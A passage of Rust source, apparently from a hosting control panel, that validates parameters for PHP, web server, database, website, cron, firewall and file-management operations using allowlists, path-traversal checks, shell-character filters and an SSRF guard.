                        "settings must not be empty".into(),
                    ));
                }
                for (k, v) in settings {
                    if !matches!(
                        k.as_str(),
                        "max_execution_time"
                            | "memory_limit"
                            | "post_max_size"
                            | "upload_max_filesize"
                            | "display_errors"
                            | "date.timezone"
                            | "disable_functions"
                            | "session.save_handler"
                            | "session.save_path"
                    ) {
                        return Err(RegistryError::InvalidParameters(format!(
                            "disallowed php.ini key '{k}'"
                        )));
                    }
                    if v.contains('\n') || v.contains('\r') || v.contains('\0') {
                        return Err(RegistryError::InvalidParameters(
                            "php.ini value contains control characters".into(),
                        ));
                    }
                }
                Ok(())
            }
            Self::PhpReadLogs { version, .. } => validate_php_version(version),
            Self::PhpPoolUpsert {
                pool_name,
                version,
                user,
                group,
                listen_socket,
                pm_mode,
                max_children,
                min_spare_servers,
                max_spare_servers,
                ..
            } => {
                validate_slug(pool_name, "pool_name")?;
                validate_php_version(version)?;
                validate_slug(user, "user")?;
                validate_slug(group, "group")?;
                if user == "root" || group == "root" {
                    return Err(RegistryError::InvalidParameters(
                        "PHP-FPM pool must not run as root".into(),
                    ));
                }
                if listen_socket.contains("..")
                    || listen_socket.contains('\0')
                    || !listen_socket.starts_with("/run/php/")
                    || !listen_socket.ends_with(".sock")
                {
                    return Err(RegistryError::InvalidParameters(
                        "listen_socket must be a .sock path inside /run/php/".into(),
                    ));
                }
                if !matches!(pm_mode.as_str(), "dynamic" | "static" | "ondemand") {
                    return Err(RegistryError::InvalidParameters(
                        "pm_mode must be dynamic, static, or ondemand".into(),
                    ));
                }
                if *max_children == 0
                    || min_spare_servers > max_spare_servers
                    || max_spare_servers > max_children
                {
                    return Err(RegistryError::InvalidParameters(
                        "invalid PHP-FPM process manager bounds".into(),
                    ));
                }
                Ok(())
            }
            Self::PhpPoolDelete { version, pool_name } => {
                validate_php_version(version)?;
                validate_slug(pool_name, "pool_name")
            }
            Self::WebServerInstall { .. }
            | Self::WebServerTestConfig { .. }
            | Self::WebServerManageService { .. }
            | Self::DatabaseEngineInstall { .. }
            | Self::DatabaseEngineManageService { .. } => Ok(()),
            Self::WebServerEnableServerBlock { name }
            | Self::WebServerDisableServerBlock { name }
            | Self::ApacheVhostEnable { name }
            | Self::ApacheVhostDisable { name }
            | Self::ApacheVhostDelete { name } => validate_slug(name, "name"),
            Self::ApacheVhostUpsert {
                name,
                server_name,
                listen_port,
                document_root,
                ..
            } => {
                validate_slug(name, "name")?;
                if server_name.is_empty()
                    || server_name.contains('\0')
                    || server_name.contains('\n')
                    || server_name.contains(' ')
                {
                    return Err(RegistryError::InvalidParameters(
                        "invalid ServerName".into(),
                    ));
                }
                if *listen_port == 0 {
                    return Err(RegistryError::InvalidParameters(
                        "listen_port must be 1..=65535".into(),
                    ));
                }
                if document_root.contains("..")
                    || document_root.contains('\0')
                    || (!document_root.starts_with("/www/wwwroot/")
                        && !document_root.starts_with("/var/www/"))
                {
                    return Err(RegistryError::InvalidParameters(
                        "document_root must be inside /var/www/".into(),
                    ));
                }
                Ok(())
            }
            Self::PhpMyAdminConfigure {
                php_version,
                bind_mode,
                domain,
                ..
            } => {
                validate_php_version(php_version)?;
                if !matches!(bind_mode.as_str(), "loopback" | "https") {
                    return Err(RegistryError::InvalidParameters(
                        "bind_mode must be 'loopback' or 'https'".into(),
                    ));
                }
                if bind_mode == "https" {
                    let dom = domain.as_deref().unwrap_or("");
                    if dom.is_empty()
                        || dom.contains("..")
                        || dom.contains('\0')
                        || dom.contains(' ')
                    {
                        return Err(RegistryError::InvalidParameters(
                            "valid domain is required when bind_mode is 'https'".into(),
                        ));
                    }
                }
                Ok(())
            }
            Self::PhpMyAdminUninstall => Ok(()),
            Self::DatabaseCreate { database_name, .. }
            | Self::DatabaseDrop { database_name, .. } => {
                validate_db_identifier(database_name, "database_name")
            }
            Self::DatabaseUserCreate {
                username,
                host,
                password,
                database_name,
                ..
            } => {
                validate_db_identifier(username, "username")?;
                validate_db_host(host)?;
                if password.len() < 8 || password.len() > 128 {
                    return Err(RegistryError::InvalidParameters(
                        "password length must be 8..=128 characters".into(),
                    ));
                }
                if let Some(db) = database_name {
                    validate_db_identifier(db, "database_name")?;
                }
                Ok(())
            }
            Self::DatabaseUserDrop { username, host, .. } => {
                validate_db_identifier(username, "username")?;
                validate_db_host(host)
            }
            Self::WebsiteProvision {
                domain,
                site_slug,
                php_version,
                ..
            }
            | Self::WebsiteRemove {
                domain,
                site_slug,
                php_version,
                ..
            } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)?;
                if let Some(ver) = php_version {
                    validate_php_version(ver)?;
                }
                Ok(())
            }
            Self::WebsiteSuspend { domain, site_slug }
            | Self::WebsiteUnsuspend { domain, site_slug } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)?;
                Ok(())
            }
            Self::WebsiteAliasAdd {
                site_slug,
                alias_domain,
            }
            | Self::WebsiteAliasRemove {
                site_slug,
                alias_domain,
            } => {
                validate_site_slug(site_slug)?;
                validate_domain_name(alias_domain)?;
                Ok(())
            }
            Self::WebsiteIssueSsl {
                domain,
                domains,
                email,
                config,
                ..
            } => {
                validate_domain_name(domain)?;
                validate_email(email)?;
                validate_cert_domains(domain, domains)?;
                if let Some(cfg) = config {
                    validate_site_config_payload(cfg)?;
                }
                Ok(())
            }
            Self::WebsiteRenewSsl {
                domain,
                domains,
                email,
                config,
                ..
            } => {
                validate_domain_name(domain)?;
                validate_cert_domains(domain, domains)?;
                if let Some(email) = email {
                    validate_email(email)?;
                }
                if let Some(cfg) = config {
                    validate_site_config_payload(cfg)?;
                }
                Ok(())
            }
            Self::WebsiteHealthCheck { domain, site_slug } => {
                validate_domain_name(domain)?;
                validate_site_slug(site_slug)
            }
            Self::BackupCreate {
                site_slug,
                retention_days,
            } => {
                validate_site_slug(site_slug)?;
                if *retention_days == 0 || *retention_days > 365 {
                    return Err(RegistryError::InvalidParameters(
                        "retention_days must be 1..=365".into(),
                    ));
                }
                Ok(())
            }
            Self::BackupRestore {
                site_slug,
                archive_name,
            } => {
                validate_site_slug(site_slug)?;
                validate_slug(archive_name, "archive_name")
            }
            Self::CronUpsert {
                job_slug,
                schedule,
                site_slug,
                command_kind,
            } => {
                validate_site_slug(job_slug)?;
                validate_site_slug(site_slug)?;
                validate_cron_schedule(schedule)?;
                if !matches!(
                    command_kind.as_str(),
                    "wp_cron" | "artisan_schedule" | "backup_site"
                ) {
                    return Err(RegistryError::InvalidParameters(
                        "command_kind must be one of: wp_cron, artisan_schedule, backup_site"
                            .into(),
                    ));
                }
                Ok(())
            }
            Self::CronRemove { job_slug } => validate_site_slug(job_slug),
            Self::GitDeploy {
                site_slug,
                repo_url,
                branch,
                ..
            } => {
                validate_site_slug(site_slug)?;
                if !repo_url.starts_with("https://")
                    || repo_url
                        .chars()
                        .any(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|'))
                {
                    return Err(RegistryError::InvalidParameters(
                        "repo_url must be a clean HTTPS URL".into(),
                    ));
                }
                validate_slug(branch, "branch")
            }
            Self::FirewallAllowPort { port, protocol }
            | Self::FirewallDenyPort { port, protocol } => {
                if *port == 0 {
                    return Err(RegistryError::InvalidParameters(
                        "port must be 1..=65535".into(),
                    ));
                }
                if !matches!(protocol.as_str(), "tcp" | "udp") {
                    return Err(RegistryError::InvalidParameters(
                        "protocol must be 'tcp' or 'udp'".into(),
                    ));
                }
                Ok(())
            }
            Self::StorageInspect | Self::DockerStatus => Ok(()),
            Self::SiteSetQuota { site_slug, disk_mb } => {
                validate_site_slug(site_slug)?;
                if *disk_mb == 0 {
                    return Err(RegistryError::InvalidParameters(
                        "disk_mb must be > 0".into(),
                    ));
                }
                Ok(())
            }
            Self::SiteToggleWaf { domain, .. } => validate_domain_name(domain),
            Self::BackupOffsiteSync {
                site_slug,
                remote_name,
            } => {
                validate_site_slug(site_slug)?;
                validate_slug(remote_name, "remote_name")
            }
            Self::SftpConfigureUser { site_slug, .. } => validate_site_slug(site_slug),
            Self::ApplicationConfigWrite { content, .. } => {
                if content.len() > 256 * 1024 || content.contains('\0') {
                    return Err(RegistryError::InvalidParameters(
                        "config content exceeds 256 KiB or contains NUL bytes".into(),
                    ));
                }
                Ok(())
            }
            Self::ApplicationConfigRestore {
                app_id,
                backup_name,
            } => {
                let prefix = format!("{}-", app_id.as_str());
                if backup_name.contains("..")
                    || backup_name.contains('/')
                    || backup_name.contains('\\')
                    || !backup_name.starts_with(&prefix)
                    || !backup_name.ends_with(".conf")
                {
                    return Err(RegistryError::InvalidParameters(
                        "invalid backup_name for application restore".into(),
                    ));
                }
                Ok(())
            }
            Self::ApplicationConfigValidate { .. } | Self::RedisManageService { .. } => Ok(()),
            Self::RedisSetPersistence {
                rdb_save_rules,
                aof_fsync,
                ..
            } => {
                if !matches!(aof_fsync.as_str(), "always" | "everysec" | "no") {
                    return Err(RegistryError::InvalidParameters(
                        "aof_fsync must be 'always', 'everysec', or 'no'".into(),
                    ));
                }
                for rule in rdb_save_rules {
                    let parts: Vec<&str> = rule.split_whitespace().collect();
                    if parts.len() != 2
                        || parts[0].parse::<u64>().is_err()
                        || parts[1].parse::<u64>().is_err()
                    {
                        return Err(RegistryError::InvalidParameters(format!(
                            "invalid RDB save rule '{rule}'; expected '<seconds> <changes>'"
                        )));
                    }
                }
                Ok(())
            }
            Self::DatabaseGrantPrivileges {
                database_name,
                username,
                privileges,
                ..
            }
            | Self::DatabaseRevokePrivileges {
                database_name,
                username,
                privileges,
                ..
            } => {
                validate_db_identifier(database_name, "database_name")?;
                validate_db_identifier(username, "username")?;
                if privileges.is_empty() {
                    return Err(RegistryError::InvalidParameters(
                        "privileges must not be empty".into(),
                    ));
                }
                for p in privileges {
                    if !matches!(
                        p.as_str(),
                        "SELECT"
                            | "INSERT"
                            | "UPDATE"
                            | "DELETE"
                            | "CREATE"
                            | "DROP"
                            | "ALTER"
                            | "INDEX"
                            | "ALL PRIVILEGES"
                    ) {
                        return Err(RegistryError::InvalidParameters(format!(
                            "disallowed privilege '{p}'"
                        )));
                    }
                }
                Ok(())
            }
            Self::DatabaseUserSetPassword {
                username, password, ..
            } => {
                validate_db_identifier(username, "username")?;
                if password.len() < 8 {
                    return Err(RegistryError::InvalidParameters(
                        "database password must be at least 8 characters".into(),
                    ));
                }
                Ok(())
            }
            Self::FileWrite {
                path,
                content,
                create_parents: _,
                overwrite: _,
            } => {
                validate_managed_path(path, "path")?;
                if content.len() > 2 * 1024 * 1024 || content.contains('\0') {
                    return Err(RegistryError::InvalidParameters(
                        "file content exceeds 2 MiB or contains NUL bytes".into(),
                    ));
                }
                Ok(())
            }
            Self::FileMkdir { path } => validate_managed_path(path, "path"),
            Self::FileRename { from, to }
            | Self::FileCopy { from, to }
            | Self::FileMove { from, to } => {
                validate_managed_path(from, "from")?;
                validate_managed_path(to, "to")?;
                if from == to {
                    return Err(RegistryError::InvalidParameters(
                        "source and target paths must differ".into(),
                    ));
                }
                Ok(())
            }
            Self::FileDelete { path, .. } => validate_managed_path(path, "path"),
            Self::FileRestore { recycle_id } | Self::FilePurge { recycle_id } => {
                validate_recycle_id(recycle_id)
            }
            Self::FileEmptyRecycle { root } => {
                if let Some(root) = root {
                    validate_managed_path(root, "root")?;
                }
                Ok(())
            }
            Self::FileChmod { path, mode, .. } => {
                validate_managed_path(path, "path")?;
                validate_octal_mode(mode)
            }
            Self::FileProtect { path, .. } => validate_managed_path(path, "path"),
            Self::FileCompress {
                paths,
                target,
                format,
            } => {
                if paths.is_empty() || paths.len() > 100 {
                    return Err(RegistryError::InvalidParameters(
                        "paths must contain 1..=100 entries".into(),
                    ));
                }
                for p in paths {
                    validate_managed_path(p, "paths")?;
                }
                validate_managed_path(target, "target")?;
                let suffix_ok = match format.as_str() {
                    "tar" => target.ends_with(".tar"),
                    "tar.gz" => target.ends_with(".tar.gz"),
                    _ => {
                        return Err(RegistryError::InvalidParameters(
                            "format must be 'tar' or 'tar.gz'".into(),
                        ))
                    }
                };
                if !suffix_ok {
                    return Err(RegistryError::InvalidParameters(
                        "target extension must match archive format".into(),
                    ));
                }
                Ok(())
            }
            Self::FileExtract {
                archive,
                destination,
            } => {
                validate_managed_path(archive, "archive")?;
                validate_managed_path(destination, "destination")?;
                if !archive.ends_with(".tar") && !archive.ends_with(".tar.gz") {
                    return Err(RegistryError::InvalidParameters(
                        "archive must end with .tar or .tar.gz".into(),
                    ));
                }
                Ok(())
            }
            Self::FileRemoteDownload {
                url,
                directory,
                filename,
            } => {
                validate_http_url(url, "url")?;
                validate_managed_path(directory, "directory")?;
                validate_filename(filename)?;
                Ok(())
            }
            Self::FileRoots | Self::FileRecycleList => Ok(()),
            Self::FileList {
                path,
                page,
                per_page,
            } => {
                if let Some(p) = path {
                    validate_managed_path(p, "path")?;
                }
                if *page == 0 || *per_page == 0 || *per_page > 500 {
                    return Err(RegistryError::InvalidParameters(
                        "page must be >= 1 and per_page must be 1..=500".into(),
                    ));
                }
                Ok(())
            }
            Self::FileDirSize { path } | Self::FileRead { path } | Self::FileDownload { path } => {
                validate_managed_path(path, "path")
            }
            Self::FileSearch {
                path,
                query,
                mode,
                limit,
                ..
            } => {
                if let Some(p) = path {
                    validate_managed_path(p, "path")?;
                }
                let q = query.trim();
                if q.is_empty() || q.len() > 200 || q.contains('\0') {
                    return Err(RegistryError::InvalidParameters(
                        "query must be 1..=200 characters".into(),
                    ));
                }
                if !matches!(mode.as_str(), "content" | "name") {
                    return Err(RegistryError::InvalidParameters(
                        "mode must be 'content' or 'name'".into(),
                    ));
                }
                if *limit == 0 || *limit > 200 {
                    return Err(RegistryError::InvalidParameters(
                        "limit must be 1..=200".into(),
                    ));
                }
                Ok(())
            }
            Self::FileUpload {
                directory,
                filename,
                content_base64,
                ..
            } => {
                validate_managed_path(directory, "directory")?;
                validate_filename(filename)?;
                if content_base64.len() > 45 * 1024 * 1024 {
                    return Err(RegistryError::InvalidParameters(
                        "content_base64 exceeds maximum upload size".into(),
                    ));
                }
                Ok(())
            }
            Self::WebsiteSyncConfig { config } => validate_site_config_payload(config),
            Self::WebsiteComposerInstall { site_slug, .. } => validate_site_slug(site_slug),
        }
    }
}

fn req_str(params: &serde_json::Value, key: &str) -> Result<String, RegistryError> {
    params
        .get(key)
        .and_then(|v| v.as_str())
        .map(str::to_string)
        .ok_or_else(|| RegistryError::InvalidParameters(format!("missing string field '{key}'")))
}

fn req_engine(params: &serde_json::Value) -> Result<WebServerEngine, RegistryError> {
    serde_json::from_value(
        params
            .get("engine")
            .cloned()
            .ok_or_else(|| RegistryError::InvalidParameters("missing field 'engine'".into()))?,
    )
    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))
}

fn req_db_engine(params: &serde_json::Value) -> Result<DatabaseEngine, RegistryError> {
    serde_json::from_value(
        params
            .get("engine")
            .cloned()
            .ok_or_else(|| RegistryError::InvalidParameters("missing field 'engine'".into()))?,
    )
    .map_err(|e| RegistryError::InvalidParameters(e.to_string()))
}

/// Validates a safe lowercase identifier (`[a-z0-9][a-z0-9._-]{0,63}`).
pub fn validate_slug(value: &str, field: &str) -> Result<(), RegistryError> {
    if value.is_empty() || value.len() > 64 {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be 1..=64 characters"
        )));
    }
    let mut chars = value.chars();
    let first = chars.next().unwrap_or_default();
    if !first.is_ascii_lowercase() && !first.is_ascii_digit() {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must start with a lowercase letter or digit"
        )));
    }
    if !chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '.' | '-' | '_'))
    {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' contains disallowed characters"
        )));
    }
    Ok(())
}

/// Validates supported PHP major.minor version format (e.g. `7.4`, `8.0`, `8.1`, `8.2`, `8.3`, `8.4`).
pub fn validate_php_version(version: &str) -> Result<(), RegistryError> {
    let valid = matches!(version, "7.4" | "8.0" | "8.1" | "8.2" | "8.3" | "8.4");
    if !valid {
        return Err(RegistryError::InvalidParameters(format!(
            "unsupported PHP version '{version}' (allowed: 7.4, 8.0, 8.1, 8.2, 8.3, 8.4)"
        )));
    }
    Ok(())
}

/// Validates MySQL/MariaDB database or user identifiers (`[a-zA-Z0-9_]{1,32}`).
pub fn validate_db_identifier(value: &str, field: &str) -> Result<(), RegistryError> {
    if value.is_empty() || value.len() > 32 {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be 1..=32 characters"
        )));
    }
    if !value.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' may only contain ASCII alphanumeric characters and '_'"
        )));
    }
    if field == "database_name"
        && matches!(
            value.to_ascii_lowercase().as_str(),
            "mysql" | "information_schema" | "performance_schema" | "sys"
        )
    {
        return Err(RegistryError::InvalidParameters(format!(
            "cannot target protected system schema '{value}'"
        )));
    }
    Ok(())
}

/// Validates MySQL/MariaDB host specifiers (`localhost`, `127.0.0.1`, `%`, or IPv4).
pub fn validate_db_host(host: &str) -> Result<(), RegistryError> {
    if host == "localhost" || host == "127.0.0.1" || host == "%" {
        return Ok(());
    }
    if host.parse::<std::net::Ipv4Addr>().is_ok() {
        return Ok(());
    }
    Err(RegistryError::InvalidParameters(format!(
        "disallowed database host '{host}'"
    )))
}

/// Validates a DNS domain name (`example.com`, `sub.example.co.id`) without wildcards or shell chars.
pub fn validate_domain_name(domain: &str) -> Result<(), RegistryError> {
    if domain.is_empty() || domain.len() > 253 || !domain.contains('.') {
        return Err(RegistryError::InvalidParameters(format!(
            "invalid domain name '{domain}'"
        )));
    }
    for label in domain.split('.') {
        if label.is_empty() || label.len() > 63 || label.starts_with('-') || label.ends_with('-') {
            return Err(RegistryError::InvalidParameters(format!(
                "invalid domain label in '{domain}'"
            )));
        }
        if !label
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
        {
            return Err(RegistryError::InvalidParameters(format!(
                "domain '{domain}' must be lowercase ASCII alphanumeric or hyphen"
            )));
        }
    }
    Ok(())
}

/// Validates a site slug suitable for Linux usernames (`ru_<slug>`) and directories (`[a-z0-9_]{2,24}`).
pub fn validate_site_slug(slug: &str) -> Result<(), RegistryError> {
    if slug.len() < 2 || slug.len() > 24 {
        return Err(RegistryError::InvalidParameters(
            "site_slug must be 2..=24 characters".into(),
        ));
    }
    let first = slug.chars().next().unwrap_or_default();
    if !first.is_ascii_lowercase() {
        return Err(RegistryError::InvalidParameters(
            "site_slug must start with a lowercase letter".into(),
        ));
    }
    if !slug
        .chars()
        .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
    {
        return Err(RegistryError::InvalidParameters(
            "site_slug may only contain lowercase letters, digits, and '_'".into(),
        ));
    }
    Ok(())
}

/// Validates an email address for Let's Encrypt registration.
pub fn validate_email(email: &str) -> Result<(), RegistryError> {
    let Some((local, host)) = email.split_once('@') else {
        return Err(RegistryError::InvalidParameters(
            "invalid email address".into(),
        ));
    };
    if local.is_empty()
        || local.len() > 64
        || local
            .chars()
            .any(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '\'' | '"'))
    {
        return Err(RegistryError::InvalidParameters(
            "invalid email local part".into(),
        ));
    }
    validate_domain_name(host)
}

/// Validates a 5-field cron schedule (`m h dom mon dow`) without shell metacharacters.
pub fn validate_cron_schedule(schedule: &str) -> Result<(), RegistryError> {
    let fields: Vec<&str> = schedule.split_whitespace().collect();
    if fields.len() != 5 {
        return Err(RegistryError::InvalidParameters(
            "cron schedule must have exactly 5 whitespace-separated fields".into(),
        ));
    }
    for f in fields {
        if !f
            .chars()
            .all(|c| c.is_ascii_digit() || matches!(c, '*' | '/' | ',' | '-'))
        {
            return Err(RegistryError::InvalidParameters(format!(
                "invalid cron field '{f}'"
            )));
        }
    }
    Ok(())
}

fn has_control_chars(value: &str) -> bool {
    value.chars().any(char::is_control)
}

fn has_text_control_chars(value: &str) -> bool {
    value
        .chars()
        .any(|c| c.is_control() && !matches!(c, '\n' | '\r' | '\t'))
}

/// Validates an absolute managed filesystem path (POSIX `/...` or Windows drive path).
pub fn validate_managed_path(value: &str, field: &str) -> Result<(), RegistryError> {
    if value.is_empty() || value.len() > 1024 {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be 1..=1024 characters"
        )));
    }
    if has_control_chars(value) {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' contains control characters"
        )));
    }
    let absolute_like = value.starts_with('/') || Path::new(value).is_absolute();
    if !absolute_like {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be an absolute path"
        )));
    }
    if Path::new(value)
        .components()
        .any(|c| matches!(c, Component::ParentDir))
    {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must not contain '..' traversal segments"
        )));
    }
    Ok(())
}

fn validate_recycle_id(id: &str) -> Result<(), RegistryError> {
    if id.is_empty() || id.len() > 64 || !id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
    {
        return Err(RegistryError::InvalidParameters(
            "invalid recycle bin id".into(),
        ));
    }
    Ok(())
}

fn validate_octal_mode(mode: &str) -> Result<(), RegistryError> {
    let cleaned = mode.trim();
    if cleaned.is_empty() || cleaned.len() > 4 || !cleaned.chars().all(|c| ('0'..='7').contains(&c))
    {
        return Err(RegistryError::InvalidParameters(
            "mode must be an octal string such as '644' or '0755'".into(),
        ));
    }
    let parsed = u32::from_str_radix(cleaned, 8)
        .map_err(|_| RegistryError::InvalidParameters("invalid octal mode".into()))?;
    if parsed > 0o777 {
        return Err(RegistryError::InvalidParameters(
            "mode must be between 0000 and 0777".into(),
        ));
    }
    Ok(())
}

fn validate_filename(name: &str) -> Result<(), RegistryError> {
    if name.is_empty()
        || name.len() > 255
        || name == "."
        || name == ".."
        || name.contains('/')
        || name.contains('\\')
        || has_control_chars(name)
    {
        return Err(RegistryError::InvalidParameters(
            "filename must be a single safe path segment".into(),
        ));
    }
    Ok(())
}

/// Validates an HTTP(S) URL shape without host restrictions (for client-side redirects/upstreams).
pub fn validate_web_url(url: &str, field: &str) -> Result<(), RegistryError> {
    if url.is_empty() || url.len() > 2048 {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be a 1..=2048 character URL"
        )));
    }
    let rest = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
        .ok_or_else(|| {
            RegistryError::InvalidParameters(format!("'{field}' must use http:// or https://"))
        })?;
    if url.chars().any(|c| {
        c.is_whitespace()
            || c.is_control()
            || matches!(c, '"' | '\'' | '`' | '\\' | '<' | '>' | '{' | '}')
    }) {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' contains disallowed characters"
        )));
    }
    let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
    if authority.is_empty() {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' is missing a host"
        )));
    }
    Ok(())
}

/// Validates an HTTP(S) URL for server-side fetching and rejects loopback/private hosts (SSRF guard).
pub fn validate_http_url(url: &str, field: &str) -> Result<(), RegistryError> {
    validate_web_url(url, field)?;
    let rest = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
        .unwrap_or("");
    let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
    let host = if let Some(stripped) = authority.strip_prefix('[') {
        stripped.split(']').next().unwrap_or("")
    } else {
        authority.split(':').next().unwrap_or("")
    };
    let host_lower = host.to_ascii_lowercase();
    if host_lower.is_empty()
        || host_lower == "localhost"
        || host_lower.ends_with(".localhost")
        || host_lower == "127.0.0.1"
        || host_lower == "::1"
        || host_lower == "0.0.0.0"
    {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' targets a disallowed host"
        )));
    }
    if let Ok(ip) = host_lower.parse::<std::net::Ipv4Addr>() {
        if ip.is_private() || ip.is_loopback() || ip.is_link_local() || ip.is_unspecified() {
            return Err(RegistryError::InvalidParameters(format!(
                "'{field}' targets a private or loopback address"
            )));
        }
    }
    Ok(())
}

fn validate_redirect_target(target: &str, field: &str) -> Result<(), RegistryError> {
    if target.starts_with('/') {
        if target.starts_with("//")
            || target.len() > 1024
            || target.chars().any(|c| c.is_whitespace() || c.is_control())
        {
            return Err(RegistryError::InvalidParameters(format!(
                "'{field}' is not a safe absolute path"
            )));
        }
        return Ok(());
    }
    validate_web_url(target, field)
}

fn validate_domain_or_wildcard(domain: &str, wildcard: bool) -> Result<(), RegistryError> {
    if wildcard {
        let base = domain.strip_prefix("*.").ok_or_else(|| {
            RegistryError::InvalidParameters("wildcard domain must start with '*.'".into())
        })?;
        validate_domain_name(base)
    } else {
        if domain.contains('*') {
            return Err(RegistryError::InvalidParameters(
                "wildcard domain requires wildcard=true".into(),
            ));
        }
        validate_domain_name(domain)
    }
}

fn validate_relative_subdirectory(value: &str, field: &str) -> Result<(), RegistryError> {
    if value.is_empty() || value == "/" {
        return Ok(());
    }
    if value.len() > 512
        || value.contains('\\')
        || has_text_control_chars(value)
        || value.starts_with('/')
        || value
            .split('/')
            .any(|seg| seg == ".." || seg == "." || seg.is_empty())
    {
        return Err(RegistryError::InvalidParameters(format!(
            "'{field}' must be a safe relative subdirectory"
        )));
    }
    Ok(())
}

fn validate_rewrite_rules(rules: &str) -> Result<(), RegistryError> {
    if rules.is_empty() {
        return Ok(());
    }
    if rules.len() > 16 * 1024 || rules.contains('\0') || has_text_control_chars(rules) {
        return Err(RegistryError::InvalidParameters(
            "rewrite_rules exceed 16 KiB or contain control characters".into(),
        ));
    }
    let mut depth: i32 = 0;
    let mut quote: Option<char> = None;
    let mut escaped = false;
    for ch in rules.chars() {
        if escaped {
            escaped = false;
            continue;
        }
        if let Some(q) = quote {
            if ch == '\\' {
                escaped = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth < 0 {
                    return Err(RegistryError::InvalidParameters(
                        "rewrite_rules have unbalanced braces".into(),
                    ));
                }
            }
            _ => {}
        }
    }
    if depth != 0 || quote.is_some() {
        return Err(RegistryError::InvalidParameters(
            "rewrite_rules have unbalanced braces or quotes".into(),
        ));
    }
    for line in rules.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let first = trimmed
            .split_whitespace()
            .next()
            .unwrap_or("")
            .to_ascii_lowercase();
        if matches!(
            first.as_str(),
            "include"
                | "load_module"
                | "env"
                | "user"
                | "worker_processes"
                | "ssl_certificate"
                | "ssl_certificate_key"
        ) {
            return Err(RegistryError::InvalidParameters(format!(
                "rewrite_rules must not contain disallowed directive '{first}'"
            )));
        }
    }
    Ok(())
}

/// Validates the structured site configuration snapshot before it is rendered or applied.
pub fn validate_site_config_payload(cfg: &SiteConfigPayload) -> Result<(), RegistryError> {
    validate_domain_name(&cfg.primary_domain)?;
    validate_site_slug(&cfg.site_slug)?;
    if let Some(v) = &cfg.php_version {
        validate_php_version(v)?;
    }
    if let Some(v) = &cfg.previous_php_version {
        validate_php_version(v)?;
    }
    if cfg.domains.len() > 100 {
        return Err(RegistryError::InvalidParameters(
            "at most 100 site domains are allowed".into(),
        ));
    }
    let mut seen = std::collections::HashSet::new();
    for d in &cfg.domains {
        if d.port == 0 {
            return Err(RegistryError::InvalidParameters(
                "domain port must be 1..=65535".into(),
            ));
        }
        validate_domain_or_wildcard(&d.domain, d.wildcard)?;
        if !seen.insert((d.domain.as_str(), d.port)) {
            return Err(RegistryError::InvalidParameters(format!(
                "duplicate domain binding '{}:{}'",
                d.domain, d.port
            )));
        }
    }
    if cfg.document_root.len() > 512
        || has_control_chars(&cfg.document_root)
        || (!cfg.document_root.starts_with("/www/wwwroot/")
            && !cfg.document_root.starts_with("/var/www/"))
        || cfg.document_root.contains("..")
    {
        return Err(RegistryError::InvalidParameters(
            "document_root must be a safe path inside /var/www/".into(),
        ));
    }
    validate_relative_subdirectory(&cfg.subdirectory, "subdirectory")?;
    validate_relative_subdirectory(&cfg.running_directory, "running_directory")?;
    if cfg.index_files.len() > 20 {
        return Err(RegistryError::InvalidParameters(
            "at most 20 default documents are allowed".into(),
        ));
    }
    for idx in &cfg.index_files {
        if idx.is_empty()
            || idx.len() > 64
            || idx == "."
            || idx == ".."
            || !idx
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
        {
            return Err(RegistryError::InvalidParameters(format!(
                "invalid default document '{idx}'"
            )));
        }
    }
    validate_rewrite_rules(&cfg.rewrite_rules)?;
    if cfg.limit_access.len() > 50 {
        return Err(RegistryError::InvalidParameters(
            "at most 50 limit-access entries are allowed".into(),
        ));
    }
    for entry in &cfg.limit_access {
        validate_slug(&entry.name, "limit_access.name")?;
        if !entry.path.starts_with('/')
            || entry.path.len() > 512
            || entry.path.contains("..")
            || entry
                .path
                .chars()
                .any(|c| c.is_whitespace() || c.is_control())
        {
            return Err(RegistryError::InvalidParameters(
                "limit_access.path must be a clean absolute path".into(),
            ));
        }
        if entry.auth_user.is_empty()
            || entry.auth_user.len() > 64
            || !entry
                .auth_user
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
        {
            return Err(RegistryError::InvalidParameters(
                "limit_access.auth_user contains disallowed characters".into(),
            ));
        }
        if entry.auth_hash.is_empty()
            || entry.auth_hash.len() > 128
            || !entry
                .auth_hash
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '='))
        {
            return Err(RegistryError::InvalidParameters(
                "limit_access.auth_hash must be a base64 SHA-1 digest".into(),
            ));
        }
    }
    if cfg.redirects.len() > 100 {
        return Err(RegistryError::InvalidParameters(
            "at most 100 redirects are allowed".into(),
        ));
    }
